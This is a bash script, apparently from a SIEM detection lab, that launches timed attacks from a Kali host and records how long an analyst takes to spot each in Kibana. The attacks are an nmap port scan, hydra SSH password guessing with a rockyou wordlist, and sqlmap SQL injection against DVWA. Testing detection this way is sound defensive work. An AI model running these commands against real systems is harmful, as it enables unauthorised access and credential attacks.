#!/usr/bin/env bash
# timed-attacks.sh - Clinic SIEM timestamped attack runner (run on KALI01)
# Pilot P1-P3 for the baseline MTTD. Reused unchanged for M8 and the M9 retest.
# Lab only: refuses to run unless this host is KALI01 (203.0.113.50). Targets are fixed lab IPs.
# No data is extracted: sqlmap only identifies the injection; hydra runs for a fixed time.
#
# Usage:  ./timed-attacks.sh <run-label> [P1] [P2] [P3]
#   ./timed-attacks.sh pilot        all three attacks (baseline run)
#   ./timed-attacks.sh m8 P2        one attack
# Output: ~/clinic-attacks/<run>_<UTC time>/   results.csv, P1.log, P2.log, P3.log, sqlmap/
#         ~/clinic-attacks/all-results.csv     every run appended (KPI tables)
# Times are UTC (same as Kibana's stored @timestamp).

set -u
STAMP_NAME="Mahir Vahora"
KALI_IP="203.0.113.50"
FW_EXT="203.0.113.1"
SRV="10.10.10.30"
DVWA="http://$SRV/dvwa"
DVWA_USER="admin"; DVWA_PASS="password"
P2_USER="testuser"; P2_SECONDS=120; P2_WORDS=2000

[ $# -ge 1 ] || { echo "Usage: $0 <run-label> [P1] [P2] [P3]"; exit 1; }
RUN="$1"; shift
[[ "$RUN" =~ ^[A-Za-z0-9_-]+$ ]] || { echo "Run label: letters, digits, - and _ only"; exit 1; }
ATTACKS="${*:-P1 P2 P3}"

utc()   { date -u +%Y-%m-%dT%H:%M:%SZ; }
epoch() { date -u +%s; }
stamp() { echo; echo "$STAMP_NAME"; date; echo "UTC: $(utc)"; }
say()   { echo; echo "=== $* ==="; }

shot() {  # screenshot name; the pilot run keeps the register IDs
  local n=""
  if [ "$RUN" = "pilot" ]; then
    case "$1-$2" in
      P1-attack) n=M4-15;; P1-discover) n=M4-16;;
      P2-attack) n=M4-17;; P2-discover) n=M4-18;;
      P3-attack) n=M4-19;; P3-discover) n=M4-20;;
    esac
  else n="${RUN}-$1-$2"; fi
  echo "$n"
}

# ---------- pre-flight ----------
say "Pre-flight ($RUN: $ATTACKS)"
ip -4 -o addr show | grep -q " $KALI_IP/" || { echo "ABORT: this host is not KALI01 ($KALI_IP)."; exit 1; }
for t in nmap hydra sqlmap curl zcat; do
  command -v "$t" >/dev/null || { echo "ABORT: $t is missing"; exit 1; }
done
code=$(curl -s -o /dev/null -w '%{http_code}' --max-time 5 "http://$SRV/")
[ "$code" = "200" ] || { echo "ABORT: SRV01 web not reachable (HTTP $code). Check FW01 rule E1 and SRV01."; exit 1; }

# Clock check against SRV01 (NTP-synced) using its HTTP Date header
srv_date=$(curl -sI --max-time 5 "http://$SRV/" | awk -F': ' 'tolower($1)=="date"{print $2}' | tr -d '\r')
if [ -n "$srv_date" ]; then
  offset=$(( $(epoch) - $(date -u -d "$srv_date" +%s) ))
  echo "Kali clock minus SRV01 clock: ${offset} s"
  [ "${offset#-}" -gt 5 ] && echo "WARNING: offset over 5 s. Times in results.csv are off by that much."
else
  offset="unknown"; echo "WARNING: could not read SRV01's clock."
fi

BASE="$HOME/clinic-attacks"
OUT="$BASE/${RUN}_$(date -u +%Y%m%dT%H%M%SZ)"
mkdir -p "$OUT" && cd "$OUT" || exit 1
CSV="$OUT/results.csv"; ALL="$BASE/all-results.csv"
HDR="run,attack,attack_id,start_utc,end_utc,found_utc,attack_s,hunt_s,mttd_s,clock_offset_s,result,search_used"
echo "$HDR" > "$CSV"; [ -f "$ALL" ] || echo "$HDR" > "$ALL"

case " $ATTACKS " in *" P1 "*) sudo -v || { echo "ABORT: sudo is needed for nmap -sS"; exit 1; };; esac
case " $ATTACKS " in *" P2 "*)
  zcat /usr/share/wordlists/rockyou.txt.gz | head -n "$P2_WORDS" > "$OUT/p2-passwords.txt"
  echo "P2 wordlist: $(wc -l < "$OUT/p2-passwords.txt") passwords";;
esac
echo "Output folder: $OUT"

# ---------- attacks ----------
p1() {  # T1046 Network Service Discovery
  sudo nmap -sS -T4 -p 1-1000 "$FW_EXT"
  nmap -sV -p 22,80 "$SRV"
}

p2() {  # T1110.001 Password Guessing (fixed duration)
  timeout "$P2_SECONDS" hydra -I -l "$P2_USER" -P "$OUT/p2-passwords.txt" -t 4 "ssh://$SRV"
  true
}

dvwa_login() {  # sets SID; returns 0 on a successful login
  local jar="$OUT/dvwa.cookies" tok loc
  rm -f "$jar"
  tok=$(curl -s -c "$jar" "$DVWA/login.php" | sed -n "s/.*user_token' value='\([a-f0-9]*\)'.*/\1/p" | head -1)
  loc=$(curl -s -b "$jar" -c "$jar" -o /dev/null -w '%{redirect_url}' \
        --data "username=$DVWA_USER&password=$DVWA_PASS&Login=Login&user_token=$tok" "$DVWA/login.php")
  SID=$(awk '$6=="PHPSESSID"{print $7}' "$jar" | tail -1)
  case "$loc" in *index.php) [ -n "$SID" ];; *) return 1;; esac
}

p3() {  # T1190 Exploit Public-Facing Application (SQL injection, identification only)
  timeout 600 sqlmap -u "$DVWA/vulnerabilities/sqli/?id=1&Submit=Submit" \
    --cookie="PHPSESSID=$SID; security=low" --batch --level=2 --flush-session \
    --output-dir="$OUT/sqlmap"
  true
}

run_attack() {  # id  attack_id  description  function
  local id="$1" tid="$2" name="$3" fn="$4"
  local s_utc s_ep e_utc e_ep f_utc f_ep ans search result hunt mttd line
  say "$id: $name ($tid)"
  stamp
  s_utc=$(utc); s_ep=$(epoch); echo "START $id: $s_utc"
  "$fn" 2>&1 | tee "$OUT/$id.log"
  e_utc=$(utc); e_ep=$(epoch)
  echo; echo "END   $id: $e_utc  (attack took $((e_ep - s_ep)) s)"
  stamp
  echo
  echo ">>> SCREENSHOT $(shot "$id" attack): this terminal, now."
  echo ">>> Then hunt for $id in Kibana Discover as a manual analyst would (no rules, no dashboards)."
  read -r -p ">>> Press Enter the moment you find evidence of $id (type n + Enter to give up): " ans
  f_utc=$(utc); f_ep=$(epoch)
  if [ "$ans" = "n" ]; then result="not_found"; hunt=""; mttd=""; f_utc=""
  else result="found"; hunt=$((f_ep - e_ep)); mttd=$((f_ep - s_ep)); fi
  read -r -p ">>> One line: what did you search, and where did you find it? " search
  search=${search//\"/\'}
  line="$RUN,$id,$tid,$s_utc,$e_utc,$f_utc,$((e_ep - s_ep)),$hunt,$mttd,$offset,$result,\"$search\""
  echo "$line" >> "$CSV"; echo "$line" >> "$ALL"
  echo "RESULT $id: $result   hunt=${hunt:-n/a} s   MTTD (start to found)=${mttd:-n/a} s"
  echo ">>> SCREENSHOT $(shot "$id" discover): the Discover view with the evidence + your host CMD stamp."
  read -r -p ">>> Press Enter to continue. " _
}

for a in $ATTACKS; do
  case "$a" in
    P1) run_attack P1 T1046 "Port scan of FW01 EXT + service scan of SRV01" p1 ;;
    P2) run_attack P2 T1110.001 "SSH password guessing on SRV01 for ${P2_SECONDS} s" p2 ;;
    P3) if ! dvwa_login; then echo "SKIP P3: DVWA login failed (check the admin password)."; continue; fi
        curl -s -b "PHPSESSID=$SID; security=low" "$DVWA/vulnerabilities/sqli/?id=1&Submit=Submit" | grep -q "First name" \
          || { echo "SKIP P3: SQLi page not reachable with this session."; continue; }
        run_attack P3 T1190 "SQL injection on the DVWA patient portal" p3 ;;
    *)  echo "Unknown attack '$a' (use P1 P2 P3)" ;;
  esac
done

say "Run '$RUN' finished"
column -s, -t "$CSV"
stamp
echo "Files: $OUT"
